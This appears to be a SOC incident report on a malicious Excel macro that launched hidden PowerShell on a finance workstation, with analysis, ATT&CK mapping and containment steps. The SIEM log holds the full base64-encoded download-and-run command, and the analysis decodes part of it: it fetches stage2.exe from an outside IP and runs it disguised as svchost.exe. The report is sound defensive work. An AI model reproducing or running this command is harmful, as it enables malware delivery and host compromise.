````
# 🛡️ SOC Incident Report: Suspicious PowerShell Execution & C2 Attempt

## 📌 Executive Summary
* **Severity:** High (Escalated to Critical/P1 upon multi-host investigation)
* **Status:** Resolved / Contained
* **Incident Type:** Phishing / Malicious Script Execution / Ingress Tool Transfer

---

## 🔍 Alert Artifact (SIEM Log)
```json
{
  "timestamp": "2026-08-04T02:15:30Z",
  "event_id": 4688,
  "host": "WS-FINANCE-04",
  "user": "CORP\\jgonzalez",
  "process_name": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
  "command_line": "powershell.exe -ExecutionPolicy Bypass -NoProfile -WindowStyle Hidden -e aW52b2tlLXdlYnJlcXVlc3QgLXVyaSBodHRwOi8vMTg1LjIyMC4xMDEuNS9zdGFnZTIuZXhlIC1vdXRmaWxlICVDVVJSRU5UX1VTRVIlXEFwcERhdGFcTG9jYWxcVGVtcFxzdmNob3N0LmV4ZTsgU3RhcnQtUHJvY2VzcyAlQ1VSUkVOVF9VU0VSJVxBcHBEYXRhXExvY2FsXFRlbXBcc3ZjaG9zdC5leGU=",
  "parent_process_name": "C:\\Program Files\\Microsoft Office\\Office16\\EXCEL.EXE"
}
````

## 🛠️ Analysis & Investigation

### 1. Command Decoding

The payload was obfuscated using Base64. After decoding the string, the underlying command was revealed: `invoke-webrequest -uri http://185.220.101.5/stage2.exe -outfile %CURRENT_USER%\AppData\Local\Temp\svchost.exe; Start-Process ...`

- **Observation:** The script attempts to download a secondary payload (`stage2.exe`) from external IP `185.220.101.5` and save it as a fake `svchost.exe` in the user's `Temp` directory.
    

### 2. MITRE ATT&CK Mapping

- **Initial Access:** Phishing (T1566) — _Triggered via malicious Excel macro._
    
- **Execution:** Command and Scripting Interpreter: PowerShell (T1059.001)
    
- **Defense Evasion:** Masquerading (T1036) — _Naming malware as svchost.exe._
    
- **Command and Control:** Ingress Tool Transfer (T1105)
    

## 🚨 Containment & Response Plan (NIST Framework)

1. **Host Isolation:** Immediately isolate `WS-FINANCE-04` using EDR network containment.
    
2. **Process Termination & Cleanup:** Kill the parent `EXCEL.EXE` and `powershell.exe` process trees; remove `svchost.exe` from `AppData\Local\Temp`.
    
3. **Threat Hunting (IoCs):**
    
    - Extracted SHA256 hash of `stage2.exe`.
        
    - Ran a global EDR/SIEM query across all endpoints for matching hashes or connections to `185.220.101.5`.
        
4. **Perimeter Defense:** Submit IP `185.220.101.5` to Firewall/Proxy blocklist via SOAR playbook.
    
5. **Escalation:** Escalated to Tier 2 (IR Team) due to critical host scope (Finance Department).